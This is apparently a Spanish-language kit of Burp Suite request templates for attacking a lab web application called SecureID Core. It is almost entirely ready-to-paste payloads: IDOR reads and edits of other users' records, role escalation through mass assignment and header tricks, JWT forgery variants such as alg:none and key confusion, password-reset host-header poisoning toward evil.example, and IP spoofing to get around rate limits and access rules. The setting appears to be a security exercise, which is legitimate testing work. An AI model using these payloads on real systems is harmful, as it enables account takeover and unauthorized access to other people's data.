# Plantillas HTTP para Burp Suite (Repeater / Intruder)

Copiar cada bloque en una pestaña de Repeater (botón derecho → *Paste*; ajustar `Host`). Sustituir
`{{BASE_HOST}}`, `{{ACCESS}}`, `{{ID_B}}`, etc. `Content-Length` lo recalcula Burp.
Válidas para SecureID Core; para el sistema de otro equipo ajustar rutas tras el reconocimiento.

## Autenticación

```http
POST /api/v1/auth/login HTTP/1.1
Host: {{BASE_HOST}}
Content-Type: application/json

{"email":"{{EMAIL}}","password":"{{PASSWORD}}"}
```

```http
POST /api/v1/auth/mfa/verify HTTP/1.1
Host: {{BASE_HOST}}
Content-Type: application/json

{"mfa_token":"{{MFA_TOKEN}}","code":"123456"}
```

```http
POST /api/v1/auth/refresh HTTP/1.1
Host: {{BASE_HOST}}
Cookie: secureid_refresh={{REFRESH_JWT}}
```

## IDOR (H-01 … H-03)

```http
GET /api/v1/expenses/{{ID_B}} HTTP/1.1
Host: {{BASE_HOST}}
Authorization: Bearer {{ACCESS_A}}
```

```http
PATCH /api/v1/expenses/{{ID_B}} HTTP/1.1
Host: {{BASE_HOST}}
Authorization: Bearer {{ACCESS_A}}
Content-Type: application/json

{"amount":"9999.00"}
```

```http
POST /api/v1/expenses HTTP/1.1
Host: {{BASE_HOST}}
Authorization: Bearer {{ACCESS_A}}
Content-Type: application/json

{"description":"PoC owner","amount":"1.00","owner_id":"{{USER_B_ID}}"}
```

## Escalada vertical (V-01 … V-05)

```http
GET /api/v1/admin/users HTTP/1.1
Host: {{BASE_HOST}}
Authorization: Bearer {{ACCESS_EMPLOYEE}}
```

```http
PATCH /api/v1/admin/users/{{MY_ID}} HTTP/1.1
Host: {{BASE_HOST}}
Authorization: Bearer {{ACCESS_EMPLOYEE}}
Content-Type: application/json

{"role":"admin"}
```

```http
POST /api/v1/auth/register HTTP/1.1
Host: {{BASE_HOST}}
Content-Type: application/json

{"email":"poc@lab.test","full_name":"PoC","password":"Un-Buen-Pass-2026","role":"admin"}
```

```http
GET /api/v1/admin/%75sers HTTP/1.1
Host: {{BASE_HOST}}
Authorization: Bearer {{ACCESS_EMPLOYEE}}
X-Original-URL: /api/v1/users/me
X-HTTP-Method-Override: GET
```

```http
GET /api/v1/audit/events HTTP/1.1
Host: {{BASE_HOST}}
Authorization: Bearer {{ACCESS_EMPLOYEE}}
```

## JWT (J-01 … J-07) — usar la extensión JWT Editor sobre esta base

```http
GET /api/v1/users/me HTTP/1.1
Host: {{BASE_HOST}}
Authorization: Bearer {{ACCESS_MODIFICADO}}
```

Variantes a generar con JWT Editor: `alg:none` sin firma · firma eliminada · `sub` cambiado sin re-firmar ·
HS256 firmado con la clave pública · cabecera `jwk` embebida · `exp` en el pasado · refresh/mfa_token como access.

## Restablecimiento de contraseña (P-01 … P-05)

```http
POST /api/v1/auth/reset-password HTTP/1.1
Host: evil.example
X-Forwarded-Host: evil.example
Content-Type: application/json

{"email":"{{EMAIL}}"}
```

```http
POST /api/v1/auth/reset-password/confirm HTTP/1.1
Host: {{BASE_HOST}}
Content-Type: application/json

{"token":"{{TOKEN_YA_USADO}}","new_password":"Otra-Clave-Lab-2026"}
```

## Rate limit (A-02/A-03) — Intruder, ataque *Pitchfork*, 6 payloads

```http
POST /api/v1/auth/login HTTP/1.1
Host: {{BASE_HOST}}
X-Forwarded-For: 10.0.0.§1§
Content-Type: application/json

{"email":"victima§1§@lab.test","password":"intento-§1§"}
```

## ABAC (B-02/B-03)

```http
POST /api/v1/expenses HTTP/1.1
Host: {{BASE_HOST}}
Authorization: Bearer {{ACCESS_EMPLOYEE}}
Date: Wed, 18 Nov 2026 15:00:00 GMT
X-Timezone: Asia/Tokyo
Content-Type: application/json

{"description":"Fuera de horario","amount":"1.00"}
```

```http
GET /api/v1/admin/users HTTP/1.1
Host: {{BASE_HOST}}
Authorization: Bearer {{ACCESS_ADMIN_MFA}}
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
Forwarded: for=127.0.0.1
True-Client-IP: 127.0.0.1
```
